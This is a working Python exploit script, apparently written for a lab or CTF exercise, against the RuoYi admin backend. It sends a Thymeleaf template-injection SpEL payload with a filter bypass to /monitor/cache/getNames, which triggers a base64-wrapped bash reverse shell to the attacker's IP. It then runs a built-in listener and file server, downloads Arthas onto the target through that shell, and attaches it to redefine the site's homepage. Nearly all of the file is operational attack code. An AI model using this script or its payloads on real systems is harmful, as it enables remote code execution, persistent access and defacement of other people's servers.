#!/usr/bin/env python3
# ruoyi / RW：后台 Thymeleaf SSTI -> 反弹 shell -> arthas redefine 首页
import base64
import os
import socket
import threading
import time

import requests

TARGET_IP = os.environ.get("TARGET_IP", "192.168.191.110")
TARGET_PORT = os.environ.get("TARGET_PORT", "8080")
ATTACK_IP = os.environ.get("ATTACK_IP", "192.168.191.1")
ATTACK_PORT = int(os.environ.get("ATTACK_PORT", "4444"))
HTTP_PORT = int(os.environ.get("HTTP_PORT", "8000"))
JSESSIONID = os.environ.get("JSESSIONID", "<YOUR_SESSION>")

BASE = f"http://{TARGET_IP}:{TARGET_PORT}"

# 1) 反弹 shell 命令（base64 包裹，绕过引号）
SHELL = f"bash -i >& /dev/tcp/{ATTACK_IP}/{ATTACK_PORT} 0>&1"
B64 = base64.b64encode(SHELL.encode()).decode()
CMD = f"bash -c {{echo,{B64}}}|{{base64,-d}}|{{bash,-i}}"

# 2) SpEL payload：双层 ${} 绕过 containsExpression
SPEL = (
    'new org.springframework.expression.spel.standard.SpelExpressionParser()'
    f'.parseExpression("T(java.lang.Runtime).getRuntime().exec(\'{CMD}\')")'
)
FRAGMENT = "__|$${" + SPEL + "}|__::.x"


def exploit():
    url = f"{BASE}/monitor/cache/getNames"
    # fragment 走 GET 参数，请求本身用 POST
    r = requests.post(url, params={"fragment": FRAGMENT},
                      cookies={"JSESSIONID": JSESSIONID}, timeout=15)
    print(f"[*] POST {url} -> {r.status_code}")
    print(r.text[:500])


class Soldier(threading.Thread):
    """监听反弹 shell，自动下发 arthas 并 redefine 首页"""

    def run(self):
        srv = socket.socket()
        srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        srv.bind(("0.0.0.0", ATTACK_PORT))
        srv.listen(1)
        print(f"[*] listening on 0.0.0.0:{ATTACK_PORT}")
        conn, addr = srv.accept()
        print(f"[+] shell from {addr}")

        steps = [
            f"cd /tmp && wget http://{ATTACK_IP}:{HTTP_PORT}/arthas-packaging-4.1.1-bin.zip",
            "cd /tmp && unzip -o arthas-packaging-4.1.1-bin.zip -d arthas",
            "cd /tmp/arthas && ./install-local.sh 1 -f",
            # 后台起 arthas-boot，选进程 1（java 应用）
            "cd /tmp/arthas && printf '1\\n' | java -jar arthas-boot.jar --telnet-port 3658 --http-port 8563 &",
            "sleep 8",
            # 拿 classLoaderHash
            "echo 'sc -d *SysLoginController*' | java -jar /tmp/arthas/arthas-client.jar -p 3658 127.0.0.1",
        ]
        for s in steps:
            conn.sendall((s + "\n").encode())
            time.sleep(2)
            try:
                conn.settimeout(2)
                print(conn.recv(65535).decode(errors="replace"))
            except Exception:
                pass
        conn.close()


class FileServer(threading.Thread):
    def run(self):
        import http.server
        import functools
        handler = functools.partial(http.server.SimpleHTTPRequestHandler,
                                    directory=os.getcwd())
        with http.server.ThreadingHTTPServer(("0.0.0.0", HTTP_PORT), handler) as httpd:
            print(f"[*] file server on 0.0.0.0:{HTTP_PORT}")
            httpd.serve_forever()


if __name__ == "__main__":
    FileServer(daemon=True).start()
    Soldier(daemon=True).start()
    time.sleep(1)
    exploit()
    time.sleep(120)
